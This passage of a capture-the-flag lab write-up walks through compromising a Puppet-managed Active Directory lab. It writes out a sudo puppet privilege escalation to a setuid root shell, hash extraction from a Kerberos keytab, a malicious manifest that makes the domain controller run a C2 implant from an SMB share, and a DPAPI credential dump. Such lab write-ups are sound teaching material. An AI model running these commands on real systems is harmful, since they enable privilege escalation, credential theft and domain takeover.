The linux server (the one we are connected to) serves as the puppet master as mentioned earlier, first let's talk about how puppet works. As demonstrated in the first picture, the puppet master server takes care of system management of all the puppet agents, which in this case it's the rest of the windows machines which are `FILE01` and `DC01`. These machines send files that has all the system details called `Facts` and send them to the puppet master. In the second picture the puppet master gets the facts and generates a list of configurations (catalog) that needs to be applied to each of the agents. In the last picture the puppet agents apply the catalog that was sent to them by the puppet master.
![[Communication-Step1-1.webp]]
![[Communication-Step-2 1.webp]]
![[Communication-Step3-1.webp]]

I found the available certs which are in other words all the puppet agents that the puppet master can communicate with 
```
bash-5.1$ sudo /usr/bin/puppet cert -all
sudo: unable to resolve host puppet.puppet.vl: Temporary failure in name resolution
Warning: `puppet cert` is deprecated and will be removed in a future release.
   (location: /usr/lib/ruby/vendor_ruby/puppet/application.rb:370:in `run')
+ "dc01.puppet.vl"   (SHA256) E4:C3:42:71:83:88:08:07:6A:C5:A1:9D:FA:C2:7E:BB:D5:65:5F:71:9F:D3:BE:11:96:B7:26:CD:4F:5C:68:C6
+ "file01.puppet.vl" (SHA256) 61:ED:86:C3:55:35:36:89:D5:FC:3A:32:05:D1:23:EC:C3:F1:58:E4:D7:9A:6B:3E:65:F4:F2:F2:77:34:B0:CA
+ "pm01"             (SHA256) 94:8C:76:E9:D1:43:CA:FF:6C:06:34:80:23:02:8C:49:20:00:B2:43:62:42:16:7B:AF:4F:A6:68:F3:C2:D8:06 (alt names: "DNS:pm01", "DNS:puppet")
+ "pm01.localdomain" (SHA256) 2D:DC:44:F8:49:B6:41:B3:9A:2A:AE:B3:D2:9F:C7:6F:1F:0A:62:00:19:EB:B8:93:D6:C6:65:28:60:D9:F1:B8 (alt names: "DNS:pm01.localdomain", "DNS:puppet")
+ "puppet.puppet.vl" (SHA256) 11:65:85:DB:9F:E4:19:03:04:21:92:4B:19:03:17:6D:29:A9:E9:56:0F:04:A6:16:2B:44:46:A3:33:20:92:9C (alt names: "DNS:puppet", "DNS:puppet.puppet.vl")

```

# The Last Dance

Now that everything is clear let's move ahead with exploiting this infrastructure.
I first created an implant for the linux host and got back a session because the connection was not stable at all due to socat, connecting to the host via the C2 server was way more stabler since it was the C2 instance connecting to the host it was ran on. This worked very well for me and made enumeration easier.
I looked at this after https://gtfobins.github.io/gtfobins/puppet/ and found out how to get a root shell with sudo privileges on puppet binary. 
Let's get root
```
svc_puppet_lin_t1@puppet.vl@puppet:~$ sudo puppet apply -e 'exec { "backdoor": command => "/bin/cp /bin/bash /tmp/rootbash; /bin/chmod +s /tmp/rootbash", path => "/bin:/usr/bin" }'
Notice: Compiled catalog for puppet.puppet.vl in environment production in 0.05 seconds=> "/bin/cp /bin/bash /tmp/rootbash; /bin/chmod +s /tmp/rootbash", path => "/bin:/usr/bin" }'
Notice: /Stage[main]/Main/Exec[backdoor]/returns: executed successfully
Notice: Applied catalog in 0.03 seconds
svc_puppet_lin_t1@puppet.vl@puppet:~$ /tmp/rootbash -p
rootbash-5.1# whoami
root

```

I found `krb5.keytab` file in `/etc/` folder and I downloaded it locally. This file can be used for pivoting as it holds pairs of kerberos principals along side their encrypted keys, it's mainly used by service accounts to authenticate to kerberos without password.
I used `klist` to look at the users/service accounts that we can get keys/hashes to.
I also looked for the encrypted keys algorithms.
```
[Jan 16, 2026 - 23:56:38 (CET)] exegol-D3xt3R puppet # klist -kte ./krb5.keytab  

Keytab name: FILE:./krb5.keytab
KVNO Timestamp           Principal
---- ------------------- ------------------------------------------------------
   2 10/12/2024 19:03:54 PUPPET$@PUPPET.VL (DEPRECATED:arcfour-hmac) 
   2 10/12/2024 19:03:54 PUPPET$@PUPPET.VL (aes128-cts-hmac-sha1-96) 
   2 10/12/2024 19:03:54 PUPPET$@PUPPET.VL (aes256-cts-hmac-sha1-96) 
   2 10/12/2024 19:03:54 host/PUPPET@PUPPET.VL (DEPRECATED:arcfour-hmac) 
   2 10/12/2024 19:03:54 host/PUPPET@PUPPET.VL (aes128-cts-hmac-sha1-96) 
   2 10/12/2024 19:03:54 host/PUPPET@PUPPET.VL (aes256-cts-hmac-sha1-96) 
   2 10/12/2024 19:03:54 host/puppet.puppet.vl@PUPPET.VL (DEPRECATED:arcfour-hmac) 
   2 10/12/2024 19:03:54 host/puppet.puppet.vl@PUPPET.VL (aes128-cts-hmac-sha1-96) 
   2 10/12/2024 19:03:54 host/puppet.puppet.vl@PUPPET.VL (aes256-cts-hmac-sha1-96) 
   2 10/12/2024 19:03:54 RestrictedKrbHost/PUPPET@PUPPET.VL (DEPRECATED:arcfour-hmac) 
   2 10/12/2024 19:03:54 RestrictedKrbHost/PUPPET@PUPPET.VL (aes128-cts-hmac-sha1-96) 
   2 10/12/2024 19:03:54 RestrictedKrbHost/PUPPET@PUPPET.VL (aes256-cts-hmac-sha1-96) 
   2 10/12/2024 19:03:54 RestrictedKrbHost/puppet.puppet.vl@PUPPET.VL (DEPRECATED:arcfour-hmac) 
   2 10/12/2024 19:03:54 RestrictedKrbHost/puppet.puppet.vl@PUPPET.VL (aes128-cts-hmac-sha1-96) 
   2 10/12/2024 19:03:54 RestrictedKrbHost/puppet.puppet.vl@PUPPET.VL (aes256-cts-hmac-sha1-96) 


```

We can see that we have an entry for the `PUPPET$` machine account and the encryption type is RC4-HMAC meaning it is in deed NTLM hash.
I used this repo to extract the hashed/keys in the file https://github.com/sosdave/KeyTabExtract.
```
[Jan 16, 2026 - 23:53:03 (CET)] exegol-D3xt3R KeyTabExtract # ./keytabextract.py ../krb5.keytab 
[*] RC4-HMAC Encryption detected. Will attempt to extract NTLM hash.
[*] AES256-CTS-HMAC-SHA1 key found. Will attempt hash extraction.
[*] AES128-CTS-HMAC-SHA1 hash discovered. Will attempt hash extraction.
[+] Keytab File successfully imported.
	REALM : PUPPET.VL
	SERVICE PRINCIPAL : PUPPET$/
	NTLM HASH : fbc20cac89df657f16ca2a36338df33d
	AES-256 HASH : e9175f3f1137276eb42166f1bd69ec4fe06b9d2cf14e8b473d2ead7f7aefe43a
	AES-128 HASH : 5f314644f5101c54e5093774bc14b7f4

```
We now have the hash for the `PUPPET$` machine account, which is the linux host.

I found the available certs which are all the puppet agents that i could communicate with. 
```
bash-5.1$ sudo /usr/bin/puppet cert -all
sudo: unable to resolve host puppet.puppet.vl: Temporary failure in name resolution
Warning: `puppet cert` is deprecated and will be removed in a future release.
   (location: /usr/lib/ruby/vendor_ruby/puppet/application.rb:370:in `run')
+ "dc01.puppet.vl"   (SHA256) E4:C3:42:71:83:88:08:07:6A:C5:A1:9D:FA:C2:7E:BB:D5:65:5F:71:9F:D3:BE:11:96:B7:26:CD:4F:5C:68:C6
+ "file01.puppet.vl" (SHA256) 61:ED:86:C3:55:35:36:89:D5:FC:3A:32:05:D1:23:EC:C3:F1:58:E4:D7:9A:6B:3E:65:F4:F2:F2:77:34:B0:CA
+ "pm01"             (SHA256) 94:8C:76:E9:D1:43:CA:FF:6C:06:34:80:23:02:8C:49:20:00:B2:43:62:42:16:7B:AF:4F:A6:68:F3:C2:D8:06 (alt names: "DNS:pm01", "DNS:puppet")
+ "pm01.localdomain" (SHA256) 2D:DC:44:F8:49:B6:41:B3:9A:2A:AE:B3:D2:9F:C7:6F:1F:0A:62:00:19:EB:B8:93:D6:C6:65:28:60:D9:F1:B8 (alt names: "DNS:pm01.localdomain", "DNS:puppet")
+ "puppet.puppet.vl" (SHA256) 11:65:85:DB:9F:E4:19:03:04:21:92:4B:19:03:17:6D:29:A9:E9:56:0F:04:A6:16:2B:44:46:A3:33:20:92:9C (alt names: "DNS:puppet", "DNS:puppet.puppet.vl")

```

We can see that we have the file01, dc01 and the machine that we have a session on.
We already managed to compromise the FILE01 and we need to pivot to the get to the last service account `svc_puppet_win_t0` which should be the user responsible for pulling the manifest.
I found the right location where the agents pull the manifest config files hosted in the puppet master.
```
/etc/puppet/code/environments/production/manifests
```

I created this file that executes the C2 implant that we have in the file01 machine account, here is `site.pp` file.
I also moved the `puppet-update.exe` implant to the open smb share on file01( Since it was the only way we can access the implant from DC01) .
```
node 'dc01.puppet.vl' {  
    exec { 'pwn_dc':
        command  => 'C:\\Windows\\System32\\cmd.exe /c \\\\file01.puppet.vl\\files\\update.exe',
        logoutput => true,
    }
}

```

After waiting for a little bit (the agents fetch the manifests every minute in the logs) we can see that we get a beacon on `DC01` as the `svc_puppet_win_t0` user which is an administrator of the domain. I created a session from the beacon and connected to it.
```
sliver (BLUSHING_ERROR) > whoami

Logon ID: PUPPET\svc_puppet_win_t0
[*] Current Token ID: PUPPET\svc_puppet_win_t0

```

It turns out that the princess is in another castle, let's look for her  
```
sliver (BLUSHING_ERROR) > cat root.txt


The final flag is the password of the user "root@puppet.vl".


```

I couldn't dump credentials from lsass in memory so the user wasn't logged in, i used `sharpdpapi` to dump the password from disk. 
```
sliver (BLUSHING_ERROR) > sharpdpapi machinetriage


[*] Triaging System Credentials


Folder       : C:\Windows\System32\config\systemprofile\AppData\Local\Microsoft\Credentials

  CredFile           : 39FAB9BA3A19E88594B1D50B5E44AAA4

    guidMasterKey    : {63ae5891-bded-4f6b-8c36-f43f1b65738c}
    size             : 592
    flags            : 0x20000000 (CRYPTPROTECT_SYSTEM)
    algHash/algCrypt : 32782 (CALG_SHA_512) / 26128 (CALG_AES_256)
    description      : Local Credential Data

    LastWritten      : 4/22/2025 11:43:03 PM
    TargetName       : Domain:batch=TaskScheduler:Task:{ACFD7F3B-51A4-4B11-8428-F287E956EC4C}
    TargetAlias      : 
    Comment          : 
    UserName         : PUPPET\root
    Credential       : PUPPET{8b6626457fbee7a7e2b74a2aa6754aa9}


```

This was a very enjoyable and very dramatic lab but it came very handy in learning new techniques especially in AD red teaming and using C2 to conquer.
Happy pwning :)